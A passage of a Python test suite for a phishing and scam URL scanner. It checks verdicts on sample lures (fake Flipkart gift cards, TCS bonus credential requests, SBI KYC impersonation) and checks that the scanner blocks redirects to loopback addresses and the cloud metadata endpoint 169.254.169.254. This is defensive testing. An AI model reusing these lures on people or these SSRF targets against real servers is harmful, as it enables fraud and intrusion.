                        "threat_intel_hit": False,
                        "public_listing_found": False,
                    }
                    for i in items
                ],
            ),
        ):
            for msg in (
                "Check out this Diwali gift card https://diwali-gifts-portal.example/cards",
                "Annual employee bonus schedule updated: https://hr-payroll-updates.example/bonus",
            ):
                resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
                self.assertEqual(resp.status_code, 200)
                body = resp.json()
                self._assert_structured_evidence(body)
                self.assertEqual(body["verdict"], "NEEDS_CONTEXT", msg=msg)
                self.assertEqual(body["ui_verdict"], "NEEDS_CONTEXT", msg=msg)
                self.assertIn("UNVERIFIED_FESTIVAL_OR_BONUS_LINK_CONTEXT", body["reason_codes"], msg=msg)
                combined_expl = (body["summary"] + " " + body["reality_check"]).lower()
                self.assertNotIn("external ats or platform link", combined_expl, msg=msg)
                self.assertIn("verify", combined_expl, msg=msg)

    def test_ak5_genuine_festival_greeting_and_hr_bonus_announcement_safe(self) -> None:
        for msg in (
            "Wishing you and your family a very Happy Diwali and prosperous New Year!",
            "HR Update: Annual Diwali bonus has been approved for all eligible employees and will reflect in October payroll. No action required.",
            "All employees are invited to the Christmas gift exchange and lunch celebration in the main cafeteria at 4 PM.",
            "We received gift hampers from our vendor for Diwali.",
        ):
            resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
            self.assertEqual(resp.status_code, 200)
            body = resp.json()
            self._assert_structured_evidence(body)
            self.assertEqual(body["verdict"], "SAFE", msg=msg)
            self.assertEqual(body["detected_trap_type"], "safe_official_resource", msg=msg)
            self.assertIn("NO_THREAT_INDICATORS_DETECTED", body["reason_codes"], msg=msg)

    def _post_with_mocked_network(self, msg: str) -> dict:
        from engines.url_engine import UrlEntropyEngine

        fake_meta = lambda u, **kw: {
            "fetch_status": "SKIPPED",
            "http_status": None,
            "final_url": u,
            "redirect_hops": [],
            "page_title": None,
            "meta_description": None,
            "source": "MOCK",
            "reason": "Mocked in test",
            "cross_domain_redirect": False,
        }
        with (
            mock.patch("engines.url_engine.inspect_live_url_metadata", side_effect=fake_meta),
            mock.patch.object(UrlEntropyEngine, "_safe_whois_age_days", return_value=None),
            mock.patch(
                "engines.url_reputation_engine.url_reputation_client.lookup_many",
                side_effect=lambda items: [
                    {
                        "normalized_url": i.get("normalized_url"),
                        "query_audit": i.get("query_audit"),
                        "reputation_sources": [],
                        "cached": False,
                        "threat_intel_hit": False,
                        "public_listing_found": False,
                    }
                    for i in items
                ],
            ),
        ):
            resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
            self.assertEqual(resp.status_code, 200)
            return resp.json()

    def test_al1_flipkart_impersonation_excludes_bank_brand_code(self) -> None:
        msg = (
            "Congratulations! You won a free Flipkart Diwali gift card worth Rs 5000. "
            "Claim your shopping voucher at https://flipkart-festive-gift.example/claim"
        )
        body = self._post_with_mocked_network(msg)
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertIn("BRAND_IMPERSONATION", body["reason_codes"])
        self.assertNotIn("BANK_BRAND_IMPERSONATION", body["reason_codes"])

    def test_al2_tcs_impersonation_excludes_bank_brand_code(self) -> None:
        msg = "TCS annual bonus portal: Login with your Employee ID and password at https://tcs-hr-bonus.example/login"
        body = self._post_with_mocked_network(msg)
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertIn("BRAND_IMPERSONATION", body["reason_codes"])
        self.assertNotIn("BANK_BRAND_IMPERSONATION", body["reason_codes"])

    def test_al3_actual_bank_impersonation_still_emits_bank_brand_code(self) -> None:
        msg = (
            "Dear customer, your SBI YONO bank account will be blocked today. "
            "Verify your banking credentials immediately at https://sbi-kyc-update.example/login"
        )
        body = self._post_with_mocked_network(msg)
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertIn("BANK_BRAND_IMPERSONATION", body["reason_codes"])
        self.assertEqual(body["evidence"]["bank_impersonation"]["status"], "DETECTED")

    def test_al4_benign_non_bank_brand_mention_no_impersonation_codes(self) -> None:
        for msg in (
            "Wishing all TCS and Flipkart teams a very Happy Diwali and prosperous New Year!",
            "Shop Flipkart Big Billion Days offers at https://www.flipkart.com/offers",
        ):
            body = self._post_with_mocked_network(msg)
            self._assert_structured_evidence(body)
            self.assertEqual(body["verdict"], "SAFE", msg=msg)
            self.assertEqual(body["evidence"]["bank_impersonation"]["status"], "NOT_DETECTED", msg=msg)
            self.assertNotIn("BANK_BRAND_IMPERSONATION", body["reason_codes"], msg=msg)
            self.assertNotIn("BRAND_IMPERSONATION", body["reason_codes"], msg=msg)

    def test_al5_gift_bait_and_credential_harvesting_evidence_preserved(self) -> None:
        gift_body = self._post_with_mocked_network(
            "Congratulations! You won a free Flipkart Diwali gift card worth Rs 5000. "
            "Claim your shopping voucher at https://flipkart-festive-gift.example/claim"
        )
        self.assertIn("PRIZE_CASHBACK_BAIT", gift_body["reason_codes"])
        self.assertTrue(any("reward / lottery bait" in x.lower() for x in gift_body["detected_evidence"]))

        cred_body = self._post_with_mocked_network(
            "TCS HR notice: Login with your Employee ID and password at https://tcs-hr-bonus.example/login"
        )
        self.assertEqual(cred_body["evidence"]["credential_request"]["status"], "DETECTED")
        self.assertIn("CREDENTIAL_HARVESTING_REQUEST", cred_body["reason_codes"])

    def test_am1_dns_rebinding_and_validated_ip_connection_consistency(self) -> None:
        _LIVE_META_CACHE.clear()
        import httpcore  # type: ignore

        connected_targets = []
        raw_http_sent = []

        class _FakePinnedStream(httpcore.NetworkStream):
            def __init__(self) -> None:
                self._buf = (
                    b"HTTP/1.1 200 OK\r\n"
                    b"Content-Type: text/html; charset=utf-8\r\n"
                    b"Content-Length: 74\r\n"
                    b"Connection: close\r\n\r\n"
                    b"<html><head><title>Pinned Public Page</title></head><body>OK</body></html>"
                )
                self._pos = 0

            def read(self, max_bytes: int, timeout: float | None = None) -> bytes:
                if self._pos >= len(self._buf):
                    return b""
                chunk = self._buf[self._pos : self._pos + max_bytes]
                self._pos += len(chunk)
                return chunk

            def write(self, buffer: bytes, timeout: float | None = None) -> None:
                raw_http_sent.append(bytes(buffer))

            def close(self) -> None:
                return None

            def start_tls(
                self,
                ssl_context,
                server_hostname: str | None = None,
                timeout: float | None = None,
            ) -> httpcore.NetworkStream:
                return self

            def get_extra_info(self, info: str):
                return None

        def _fake_connect_tcp(
            self_backend,
            host: str,
            port: int,
            timeout=None,
            local_address=None,
            socket_options=None,
        ):
            connected_targets.append((host, port))
            return _FakePinnedStream()

        # Even if a 2nd DNS lookup would rebind to 127.0.0.1, pinning ensures only 93.184.216.34 is used
        getaddr_calls = []

        def _rebind_getaddrinfo(host, port, *args, **kwargs):
            getaddr_calls.append(host)
            if len(getaddr_calls) == 1:
                return [(2, 1, 6, "", ("93.184.216.34", 0))]
            return [(2, 1, 6, "", ("127.0.0.1", 0))]

        with (
            mock.patch("socket.getaddrinfo", side_effect=_rebind_getaddrinfo),
            mock.patch.object(httpcore.SyncBackend, "connect_tcp", _fake_connect_tcp),
        ):
            meta = inspect_live_url_metadata(
                "http://rebinding-victim.org/check", use_cache=False
            )

        self.assertEqual(meta["fetch_status"], "OK")
        self.assertEqual(meta["page_title"], "Pinned Public Page")
        self.assertEqual(meta["resolved_ip"], "93.184.216.34")
        self.assertEqual(connected_targets, [("93.184.216.34", 80)])
        self.assertEqual(len(getaddr_calls), 1)
        sent_blob = b"".join(raw_http_sent).decode("latin1")
        self.assertIn("Host: rebinding-victim.org", sent_blob)

        # Fail closed if pinned transport initialization itself fails
        with (
            mock.patch("socket.getaddrinfo", return_value=[(2, 1, 6, "", ("93.184.216.34", 0))]),
            mock.patch(
                "engines.url_reputation_engine._build_pinned_httpx_transport",
                side_effect=RuntimeError("transport init failed"),
            ),
        ):
            fail_closed = inspect_live_url_metadata(
                "https://fail-closed-pin.org/check", use_cache=False
            )
        self.assertEqual(fail_closed["fetch_status"], "ERROR")
        self.assertIn("Fail-closed", fail_closed["reason"])

    def test_am2_redirect_to_private_or_loopback_ip_blocked_before_connect(self) -> None:
        _LIVE_META_CACHE.clear()
        import httpx  # type: ignore

        calls = []

        class _FakeResp:
            def __init__(self, status_code: int, headers: dict, chunks: list[bytes]):
                self.status_code = status_code
                self.headers = headers
                self._chunks = chunks

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter(self._chunks)

        class _FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def stream(self, method: str, url: str, **kwargs):
                calls.append(url)
                return _FakeResp(302, {"location": "http://127.0.0.1:8080/admin"}, [])

        offline_rep = UrlReputationClient(cache_db_path=":memory:", enable_remote=False)
        eng = UrlEntropyEngine(
            whois_timeout_sec=0.5, enable_whois=False, enable_reputation=True, reputation_client=offline_rep
        )
        with (
            mock.patch("socket.getaddrinfo", return_value=[(2, 1, 6, "", ("93.184.216.34", 0))]),
            mock.patch.object(httpx, "Client", _FakeClient),
        ):
            meta = eng.analyze(url="https://ssrf-redirect-check.org/start")

        self.assertEqual(len(calls), 1)
        item = meta["urls_analyzed"][0]
        self.assertEqual(item["live_metadata"]["fetch_status"], "SSRF_BLOCKED")
        self.assertIn("SSRF_BLOCKED", item["lexical_flags"])
        self.assertIn("SSRF_BLOCKED_REDIRECT", item["lexical_flags"])
        self.assertEqual(item["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_am3_redirect_loop_terminates_immediately(self) -> None:
        _LIVE_META_CACHE.clear()
        import httpx  # type: ignore

        calls = []

        class _FakeResp:
            def __init__(self, status_code: int, headers: dict):
                self.status_code = status_code
                self.headers = headers

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        class _FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def stream(self, method: str, url: str, **kwargs):
                calls.append(url)
                if url.endswith("/a"):
                    return _FakeResp(302, {"location": "https://loop-check.org/b"})
                return _FakeResp(302, {"location": "https://loop-check.org/a"})

        with (
            mock.patch("socket.getaddrinfo", return_value=[(2, 1, 6, "", ("93.184.216.34", 0))]),
            mock.patch.object(httpx, "Client", _FakeClient),
        ):
            meta = inspect_live_url_metadata("https://loop-check.org/a", use_cache=False)

        self.assertEqual(len(calls), 2)
        self.assertEqual(meta["fetch_status"], "ERROR")
        self.assertTrue(meta.get("redirect_loop"))
        self.assertIn("Redirect loop detected", meta["reason"])

    def test_am4_cumulative_redirect_deadline_enforced(self) -> None:
        _LIVE_META_CACHE.clear()
        import httpx  # type: ignore

        hop_timeouts = []
        now = {"t": 100.0}

        def _fake_monotonic() -> float:
            return now["t"]

        class _FakeResp:
            def __init__(self, status_code: int, headers: dict):
                self.status_code = status_code
                self.headers = headers

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        class _FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def stream(self, method: str, url: str, **kwargs):
                hop_timeouts.append(kwargs.get("timeout"))
                now["t"] += 0.28
                idx = len(hop_timeouts)
                return _FakeResp(302, {"location": f"https://slow-chain.org/hop{idx}"})

        with (
            mock.patch("socket.getaddrinfo", return_value=[(2, 1, 6, "", ("93.184.216.34", 0))]),
            mock.patch("engines.url_reputation_engine.time.monotonic", side_effect=_fake_monotonic),
            mock.patch.object(httpx, "Client", _FakeClient),
        ):
            meta = inspect_live_url_metadata(
                "https://slow-chain.org/start",
                timeout_sec=0.5,
                max_redirects=4,
                use_cache=False,
            )

        self.assertEqual(meta["fetch_status"], "TIMEOUT")
        self.assertIn("cumulative timeout budget", meta["reason"].lower())
        self.assertEqual(len(hop_timeouts), 2)
        self.assertLess(hop_timeouts[1].read, hop_timeouts[0].read)

    def test_am5_ip_literal_formatting_and_public_redirect_preserved(self) -> None:
        _LIVE_META_CACHE.clear()
        import httpx  # type: ignore
        from engines.url_engine import _split_domain_parts

        ip_parts = _split_domain_parts("127.0.0.1")
        self.assertEqual(ip_parts["registered_domain"], "127.0.0.1")
        self.assertNotEqual(ip_parts["registered_domain"], "0.1")

        class _FakeResp:
            def __init__(self, status_code: int, headers: dict, chunks: list[bytes]):
                self.status_code = status_code
                self.headers = headers
                self._chunks = chunks

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter(self._chunks)

        class _FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def stream(self, method: str, url: str, **kwargs):
                if "ssrf-ip-fmt.org" in url:
                    return _FakeResp(302, {"location": "http://127.0.0.1:8080/admin"}, [])
                if "promo-public.org" in url:
                    return _FakeResp(302, {"location": "https://dest-public.org/welcome"}, [])
                return _FakeResp(
                    200,
                    {"content-type": "text/html"},
                    [b"<html><head><title>Public Landing</title></head><body>Welcome</body></html>"],
                )

        offline_rep = UrlReputationClient(cache_db_path=":memory:", enable_remote=False)
        eng = UrlEntropyEngine(
            whois_timeout_sec=0.5, enable_whois=False, enable_reputation=True, reputation_client=offline_rep
        )
        with (
            mock.patch("socket.getaddrinfo", return_value=[(2, 1, 6, "", ("93.184.216.34", 0))]),
            mock.patch.object(httpx, "Client", _FakeClient),
        ):
            ssrf_meta = eng.analyze(url="https://ssrf-ip-fmt.org/start")
            pub_meta = eng.analyze(url="https://promo-public.org/go")

        ssrf_flags = ssrf_meta["urls_analyzed"][0]["lexical_flags"]
        self.assertIn("CROSS_DOMAIN_REDIRECT (ssrf-ip-fmt.org -> 127.0.0.1)", ssrf_flags)
        self.assertFalse(any("-> 0.1" in f for f in ssrf_flags), msg=ssrf_flags)

        pub_item = pub_meta["urls_analyzed"][0]
        self.assertEqual(pub_item["live_metadata"]["fetch_status"], "OK")
        self.assertEqual(pub_item["live_metadata"]["page_title"], "Public Landing")
        self.assertIn("CROSS_DOMAIN_REDIRECT (promo-public.org -> dest-public.org)", pub_item["lexical_flags"])

    def test_an1_post_dns_expired_deadline_fails_closed(self) -> None:
        _LIVE_META_CACHE.clear()
        import httpx  # type: ignore

        now = {"t": 200.0}
        stream_calls = []

        def _fake_monotonic() -> float:
            return now["t"]

        def _slow_getaddrinfo(host, port, *args, **kwargs):
            # Simulate a slow blocking DNS resolution on redirect hop exceeding remaining deadline
            if "hop2-slow-dns.org" in str(host):
                now["t"] += 0.9
            return [(2, 1, 6, "", ("93.184.216.34", 0))]

        class _FakeResp:
            status_code = 302
            headers = {"location": "https://hop2-slow-dns.org/next"}

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        class _FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def stream(self, method: str, url: str, **kwargs):
                stream_calls.append(url)
                return _FakeResp()

        with (
            mock.patch("socket.getaddrinfo", side_effect=_slow_getaddrinfo),
            mock.patch("engines.url_reputation_engine.time.monotonic", side_effect=_fake_monotonic),
            mock.patch.object(httpx, "Client", _FakeClient),
        ):
            meta = inspect_live_url_metadata(
                "https://hop1-fast.org/start", timeout_sec=0.5, use_cache=False
            )

        self.assertEqual(meta["fetch_status"], "TIMEOUT")
        self.assertIn("cumulative timeout budget", meta["reason"].lower())
        # Must fail closed right after hop2 DNS exceeded deadline, without calling stream() on hop2
        self.assertEqual(stream_calls, ["https://hop1-fast.org/start"])

    def _post_with_mocked_redirect(self, msg: str, stream_fn) -> dict:
        import httpx  # type: ignore
        from engines.url_engine import UrlEntropyEngine

        _LIVE_META_CACHE.clear()

        class _FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def stream(self, method: str, url: str, **kwargs):
                return stream_fn(url)

        with (
            mock.patch("socket.getaddrinfo", return_value=[(2, 1, 6, "", ("93.184.216.34", 0))]),
            mock.patch.object(httpx, "Client", _FakeClient),
            mock.patch.object(UrlEntropyEngine, "_safe_whois_age_days", return_value=None),
            mock.patch(
                "engines.url_reputation_engine.url_reputation_client.lookup_many",
                side_effect=lambda items: [
                    {
                        "normalized_url": i.get("normalized_url"),
                        "query_audit": i.get("query_audit"),
                        "reputation_sources": [],
                        "cached": False,
                        "threat_intel_hit": False,
                        "public_listing_found": False,
                    }
                    for i in items
                ],
            ),
        ):
            resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
            self.assertEqual(resp.status_code, 200)
            return resp.json()

    def test_ao1_short_ssrf_redirect_message_suspicious_and_do_not_open(self) -> None:
        class _FakeResp:
            status_code = 302
            headers = {"location": "http://127.0.0.1:8080/admin"}

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        body = self._post_with_mocked_redirect(
            "Open link https://ssrf-short.org/start",
            lambda _u: _FakeResp(),
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SUSPICIOUS")
        self.assertEqual(body["url_classification"], "SUSPICIOUS")
        self.assertEqual(body["risk_score"], 56.0)
        self.assertIn("SSRF_BLOCKED", body["reason_codes"])
        self.assertIn("SSRF_BLOCKED_REDIRECT", body["reason_codes"])
        u0 = body["extracted_urls"][0]
        self.assertEqual(u0["destination_preview"]["open_safety"], "DO_NOT_OPEN")
        expl = (body["summary"] + " " + body["reality_check"]).lower()
        self.assertIn("restricted internal or private network", expl)

    def test_ao2_long_ssrf_redirect_message_not_downgraded_to_unknown(self) -> None:
        class _FakeResp:
            status_code = 302
            headers = {"location": "http://127.0.0.1:8080/admin"}

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        body = self._post_with_mocked_redirect(
            "Please open this link right here to view the details https://ssrf-long.org/start",
            lambda _u: _FakeResp(),
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SUSPICIOUS")
        self.assertNotEqual(body["verdict"], "UNKNOWN")
        self.assertNotEqual(body["verdict"], "SAFE")
        self.assertEqual(body["url_classification"], "SUSPICIOUS")
        self.assertEqual(body["risk_score"], 56.0)
        self.assertIn("SSRF_BLOCKED", body["reason_codes"])
        self.assertIn("SSRF_BLOCKED_REDIRECT", body["reason_codes"])
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "DO_NOT_OPEN")
        expl = (body["summary"] + " " + body["reality_check"]).lower()
        self.assertIn("restricted internal or private network", expl)

    def test_ao3_ssrf_redirect_with_harmless_greeting_or_notice_stays_suspicious(self) -> None:
        class _FakeResp:
            status_code = 302
            headers = {"location": "http://169.254.169.254/latest/meta-data/"}

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        body = self._post_with_mocked_redirect(
            "Happy Diwali! Please check our office holiday schedule update here: https://ssrf-greeting.org/cal",
            lambda _u: _FakeResp(),
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SUSPICIOUS")
        self.assertNotIn(body["verdict"], ("SAFE", "UNKNOWN", "NEEDS_CONTEXT"))
        self.assertIn("SSRF_BLOCKED", body["reason_codes"])
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_ao4_ordinary_public_cross_domain_redirect_unchanged(self) -> None:
        class _FakeResp:
            def __init__(self, sc, headers, chunks):
                self.status_code = sc
                self.headers = headers
                self._chunks = chunks

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter(self._chunks)

        def _stream(url: str):
            if "promo-ordinary.org" in url:
                return _FakeResp(302, {"location": "https://dest-ordinary.org/welcome"}, [])
            return _FakeResp(
                200,
                {"content-type": "text/html"},
                [b"<html><head><title>Public Landing</title></head><body>Hello</body></html>"],
            )

        body = self._post_with_mocked_redirect(
            "Please check this article link when free: https://promo-ordinary.org/go",
            _stream,
        )
        self._assert_structured_evidence(body)
        self.assertNotIn("SSRF_BLOCKED", body["reason_codes"])
        self.assertNotIn("SSRF_BLOCKED_REDIRECT", body["reason_codes"])
        self.assertEqual(body["extracted_urls"][0]["live_metadata"]["fetch_status"], "OK")
        self.assertEqual(body["extracted_urls"][0]["live_metadata"]["page_title"], "Public Landing")

    def test_ao5_malicious_url_with_ssrf_redirect_retains_malicious_precedence(self) -> None:
        class _FakeResp:
            status_code = 302
            headers = {"location": "http://127.0.0.1:8080/admin"}

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        body = self._post_with_mocked_redirect(
            "Urgent SBI alert: Verify your account at https://sbi-kyc-redirect.xyz/login",
            lambda _u: _FakeResp(),
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["url_classification"], "MALICIOUS")
        self.assertIn("BRAND_IMPERSONATION", body["reason_codes"])
        self.assertIn("SSRF_BLOCKED", body["reason_codes"])
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_ap1_apk_mime_type_detected_without_body_download(self) -> None:
        body_iterated = {"called": False}

        class _FakeApkResp:
            status_code = 200
            headers = {"content-type": "application/vnd.android.package-archive"}

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                body_iterated["called"] = True
                return iter([b"PK\x03\x04FAKE_APK_BYTES"])

        body = self._post_with_mocked_redirect(
            "Check festive card here: https://festive-gift-dl.org/claim",
            lambda _u: _FakeApkResp(),
        )
        self._assert_structured_evidence(body)
        self.assertFalse(body_iterated["called"])
        self.assertEqual(body["verdict"], "SUSPICIOUS")
        self.assertIn("SUSPICIOUS_APK_DOWNLOAD", body["reason_codes"])
        u0 = body["extracted_urls"][0]
        self.assertTrue(u0["live_metadata"]["is_apk_download"])
        self.assertEqual(u0["live_metadata"]["content_type"], "application/vnd.android.package-archive")
        self.assertIn("APK_DOWNLOAD_DETECTED", u0["lexical_flags"])
        self.assertIn("APK_MIME_TYPE", u0["lexical_flags"])
        self.assertEqual(u0["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_ap2_apk_content_disposition_filename_detected(self) -> None:
        class _FakeResp:
            status_code = 200
            headers = {
                "content-type": "application/octet-stream",
                "content-disposition": 'attachment; filename="Diwali_Gift_Card.apk"',
            }

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        body = self._post_with_mocked_redirect(
            "Download your Diwali gift file here right away: https://gift-card-hub.org/get",
            lambda _u: _FakeResp(),
        )
        self._assert_structured_evidence(body)
        self.assertEqual(body["verdict"], "SUSPICIOUS")
        self.assertIn("SUSPICIOUS_APK_DOWNLOAD", body["reason_codes"])
        u0 = body["extracted_urls"][0]
        self.assertTrue(u0["live_metadata"]["is_apk_download"])
        self.assertEqual(u0["live_metadata"]["download_filename"], "Diwali_Gift_Card.apk")
        self.assertIn("APK_DOWNLOAD_DETECTED", u0["lexical_flags"])
        self.assertIn("APK_CONTENT_DISPOSITION", u0["lexical_flags"])
        self.assertIn("Diwali_Gift_Card.apk", body["summary"])
        self.assertEqual(u0["destination_preview"]["open_safety"], "DO_NOT_OPEN")

    def test_ap3_generic_binary_zip_pdf_image_not_classified_as_apk(self) -> None:
        class _FakeResp:
            def __init__(self, headers):
                self.status_code = 200
                self.headers = headers

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        cases = [
            ("https://files-hub.org/raw", {"content-type": "application/octet-stream"}),
            (
                "https://files-hub.org/bundle",
                {
                    "content-type": "application/zip",
                    "content-disposition": 'attachment; filename="docs.zip"',
                },
            ),
            (
                "https://files-hub.org/brochure",
                {
                    "content-type": "application/pdf",
                    "content-disposition": 'inline; filename="brochure.pdf"',
                },
            ),
            (
                "https://files-hub.org/banner",
                {
                    "content-type": "image/png",
                    "content-disposition": 'inline; filename="banner.png"',
                },
            ),
        ]
        for url, hdrs in cases:
            body = self._post_with_mocked_redirect(
                f"Download shared document from {url}",
                lambda _u, h=hdrs: _FakeResp(h),
            )
            self._assert_structured_evidence(body)
            u0 = body["extracted_urls"][0]
            self.assertFalse(u0["live_metadata"]["is_apk_download"], msg=url)
            self.assertNotIn("APK_DOWNLOAD_DETECTED", u0["lexical_flags"], msg=url)
            self.assertNotIn("SUSPICIOUS_APK_DOWNLOAD", body["reason_codes"], msg=url)

    def test_ap4_unverified_https_apk_not_safe_and_official_apk_not_malicious(self) -> None:
        class _FakeResp:
            def __init__(self, fname: str):
                self.status_code = 200
                self.headers = {
                    "content-type": "application/vnd.android.package-archive",
                    "content-disposition": f'attachment; filename="{fname}"',
                }

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        unverified_body = self._post_with_mocked_redirect(
            "Please open this HTTPS file link to view the notice: https://unverified-files.org/dl",
            lambda _u: _FakeResp("Festival_App.apk"),
        )
        self._assert_structured_evidence(unverified_body)
        self.assertNotEqual(unverified_body["verdict"], "SAFE")
        self.assertNotEqual(unverified_body["verdict"], "UNKNOWN")
        self.assertEqual(unverified_body["verdict"], "SUSPICIOUS")
        self.assertIn("SUSPICIOUS_APK_DOWNLOAD", unverified_body["reason_codes"])

        official_body = self._post_with_mocked_redirect(
            "Download the official app update from https://www.flipkart.com/mobile-app",
            lambda _u: _FakeResp("FlipkartOfficial.apk"),
        )
        self._assert_structured_evidence(official_body)
        self.assertNotEqual(official_body["verdict"], "SAFE")
        self.assertEqual(official_body["verdict"], "VERIFY_FIRST")
        self.assertNotIn("SUSPICIOUS_APK_DOWNLOAD", official_body["reason_codes"])
        self.assertIn("APK_DISTRIBUTION_UNVERIFIED", official_body["reason_codes"])
        self.assertEqual(official_body["extracted_urls"][0]["destination_preview"]["open_safety"], "VERIFY_FIRST")

    def test_ap5_ssrf_blocking_and_stronger_malicious_evidence_precedence(self) -> None:
        ssrf_calls = []

        class _FakeSsrfResp:
            status_code = 302
            headers = {"location": "http://127.0.0.1:8080/payload.apk"}

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        def _ssrf_stream(url: str):
            ssrf_calls.append(url)
            return _FakeSsrfResp()

        ssrf_body = self._post_with_mocked_redirect(
            "Open link https://ssrf-apk-redirect.org/start",
            _ssrf_stream,
        )
        self.assertEqual(len(ssrf_calls), 1)
        self.assertEqual(ssrf_body["extracted_urls"][0]["live_metadata"]["fetch_status"], "SSRF_BLOCKED")
        self.assertIn("SSRF_BLOCKED", ssrf_body["reason_codes"])

        class _FakeApkResp:
            status_code = 200
            headers = {
                "content-type": "application/vnd.android.package-archive",
                "content-disposition": 'attachment; filename="Flipkart_Gift.apk"',
            }

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        scam_body = self._post_with_mocked_redirect(
            "Urgent Flipkart reward: Share your OTP and install https://reward-apk-drop.org/get",
            lambda _u: _FakeApkResp(),
        )
        self._assert_structured_evidence(scam_body)
        self.assertEqual(scam_body["verdict"], "SCAM_TRAP")
        self.assertEqual(scam_body["url_classification"], "MALICIOUS")
        self.assertIn("OTP_HARVESTING_REQUEST", scam_body["reason_codes"])
        self.assertIn("SUSPICIOUS_APK_DOWNLOAD", scam_body["reason_codes"])
        self.assertIn("BRAND_IMPERSONATION", scam_body["reason_codes"])

    def test_aq1_official_allowlisted_domain_apk_not_safe_and_verify_first(self) -> None:
        class _FakeApkResp:
            status_code = 200
            headers = {
                "content-type": "application/vnd.android.package-archive",
                "content-disposition": 'attachment; filename="FlipkartApp.apk"',
            }

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        body = self._post_with_mocked_redirect(
            "Download the official mobile application from https://www.flipkart.com/mobile-app",
            lambda _u: _FakeApkResp(),
        )
        self._assert_structured_evidence(body)
        self.assertNotEqual(body["verdict"], "SAFE")
        self.assertEqual(body["verdict"], "VERIFY_FIRST")
        self.assertEqual(body["detected_trap_type"], "official_domain_apk_verify_first")
        self.assertIn("VERIFIED_OFFICIAL_HTTPS_DOMAIN", body["reason_codes"])
        self.assertIn("APK_DISTRIBUTION_UNVERIFIED", body["reason_codes"])
        self.assertNotIn("SUSPICIOUS_APK_DOWNLOAD", body["reason_codes"])
        self.assertEqual(body["extracted_urls"][0]["destination_preview"]["open_safety"], "VERIFY_FIRST")

    def test_aq2_official_domain_apk_states_distribution_verification_limitation(self) -> None:
        class _FakeApkResp:
            status_code = 200
            headers = {
                "content-type": "application/vnd.android.package-archive",
                "content-disposition": 'attachment; filename="TCSPortal.apk"',
            }

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        for msg in (
            "https://www.tcs.com/mobile-app",
            "Install the official employee app from https://www.tcs.com/mobile-app",
        ):
            body = self._post_with_mocked_redirect(msg, lambda _u: _FakeApkResp())
            self._assert_structured_evidence(body)
            self.assertEqual(body["verdict"], "VERIFY_FIRST", msg=msg)
            self.assertIn("APK_DISTRIBUTION_UNVERIFIED", body["reason_codes"], msg=msg)
            expl = (body["summary"] + " " + body["reality_check"]).lower()
            self.assertIn("cannot be verified automatically", expl, msg=msg)

    def test_aq3_unverified_apk_remains_suspicious(self) -> None:
        class _FakeApkResp:
            status_code = 200
            headers = {
                "content-type": "application/vnd.android.package-archive",
                "content-disposition": 'attachment; filename="BonusClaim.apk"',
            }

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter([])

        body = self._post_with_mocked_redirect(
            "Install this package from https://unverified-bonus-dl.org/app",
            lambda _u: _FakeApkResp(),
        )
        self._assert_structured_evidence(body)
